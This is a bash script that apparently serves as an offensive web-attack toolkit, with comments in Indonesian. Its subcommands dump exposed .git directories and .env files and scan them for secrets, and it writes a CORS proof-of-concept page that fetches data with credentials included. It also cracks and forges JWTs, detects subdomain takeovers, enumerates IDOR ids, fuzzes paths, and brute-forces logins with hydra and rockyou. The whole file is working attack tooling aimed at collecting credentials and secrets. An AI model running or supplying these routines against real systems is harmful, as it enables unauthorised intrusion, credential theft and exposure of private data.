#!/usr/bin/env bash
set -u
cd "$(dirname "$0")/.." || exit 1
PY="${PY:-$PWD/.venv/bin/python}"; [ -x "$PY" ] || PY=python3
T=${1:-}; shift || true
L=${WY_LOOT:-${WY_T:-/tmp/delen}/loot}; mkdir -p "$L"
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
ho(){ printf '%s' "$1" | sed -E 's#https?://##; s#/.*##'; }
F=$L/$(date +%H%M%S)

case "$T" in
git)   U=${1:?url}; D=$L/git-$(ho "$U"); mkdir -p "$D"
       git-dumper "$U/.git" "$D" 2>&1 | tail -3
       [ -d "$D/.git" ] && trufflehog filesystem "$D" --only-verified 2>&1 | grep -iE 'found|verified' | head -20 ;;
env)   U=${1:?url}; C=$("$PY" scripts/creds.py cfg "$(ho "$U")")
       curl -sk -A "$UA" -K "$C" "$U/.env" -o "$F.env"
       echo "saved $F.env ($(wc -c <"$F.env") B)"; grep -E '^[A-Z_]+=' "$F.env" | sed -E 's/=(.{0,6}).*/=\1…/' | head -40 ;;
cors)  U=${1:?url}; O=${2:-https://evil.ota}; C=$("$PY" scripts/creds.py cfg "$(ho "$U")")
       curl -sk -A "$UA" -H "Origin: $O" -K "$C" -D "$F.hdr" "$U" -o "$F.body"
       grep -i 'access-control-allow' "$F.hdr" || echo "tidak reflect"
       printf '<script>fetch("%s",{credentials:"include"}).then(r=>r.text()).then(t=>document.title="LEN "+t.length).catch(()=>document.title="ERR")</script>' "$U" > "$F.poc.html"
       echo "poc: $F.poc.html" ;;
jwt)   J=${1:?token}; jwt_tool "$J" -d /usr/share/wordlists/rockyou.txt -C -p 1 2>&1 | grep -iE 'cracked|secret' | head -5
       echo "-- alg none"; jwt_tool "$J" -X a 2>&1 | grep -iE 'new|payload' | head -3 ;;
takeover) H=${1:?host}; B=$(curl -sk -m 15 -A "$UA" "https://$H/" | head -c 500)
       while IFS='|' read -r fp pr; do printf '%s' "$B" | grep -qi "$fp" && echo "PROVIDER=$pr | CNAME=$(dig +short CNAME "$H") | claim: dashboard $pr"; done <<'X'
There isn't a GitHub Pages site here|GitHub Pages
No such app|Heroku
NoSuchBucket|S3
404 Web Site not found|Azure
Domain is not configured|Vercel
project not found|Netlify
X
       printf '%s' "$B" | head -c 200 ;;
idor)  TPL=${1:?url-dgn-{id}}; A=${2:-1}; Z=${3:-20}
       for i in $(seq "$A" "$Z"); do u=${TPL//\{id\}/$i}; C=$("$PY" scripts/creds.py cfg "$(ho "$u")")
         printf '%s %s\n' "$(curl -sk -A "$UA" -K "$C" -o /dev/null -w '%{http_code}/%{size_download}' "$u")" "$u"; done | tee "$F.idor"
       echo "-- size beda = kandidat, buka yang beda" ;;
fuzz)  U=${1:?url}; W=${2:-/usr/share/seclists/Discovery/Web-Content/raft-small-words.txt}
       ffuf -s -mc all -fc 404 -w "$W" -u "$U/FUZZ" -H "User-Agent: $UA" -t 40 -o "$F.json" -of json 2>/dev/null
       "$PY" -c "import json;d=json.load(open('$F.json'));[print(r['status'],r['length'],r['url']) for r in d['results']]" 2>/dev/null | head -40 ;;
loot)  "$PY" scripts/loot.py "${1:?url}" ;;
default) H=${1:?host}; UU=${2:-admin}; hydra -l "$UU" -P /usr/share/wordlists/rockyou.txt -s 443 -S "$H" http-post-form "/login:username=^USER^&password=^PASS^:F=invalid" -t 8 -f 2>&1 | grep -E 'host:|password:' | head -5 ;;
*) if [ -x "scripts/xp.d/$T.sh" ]; then exec "scripts/xp.d/$T.sh" "$@"; else echo "xp: $(ls scripts/xp.d | tr "\n" " ")"; exit 1; fi ;;
esac
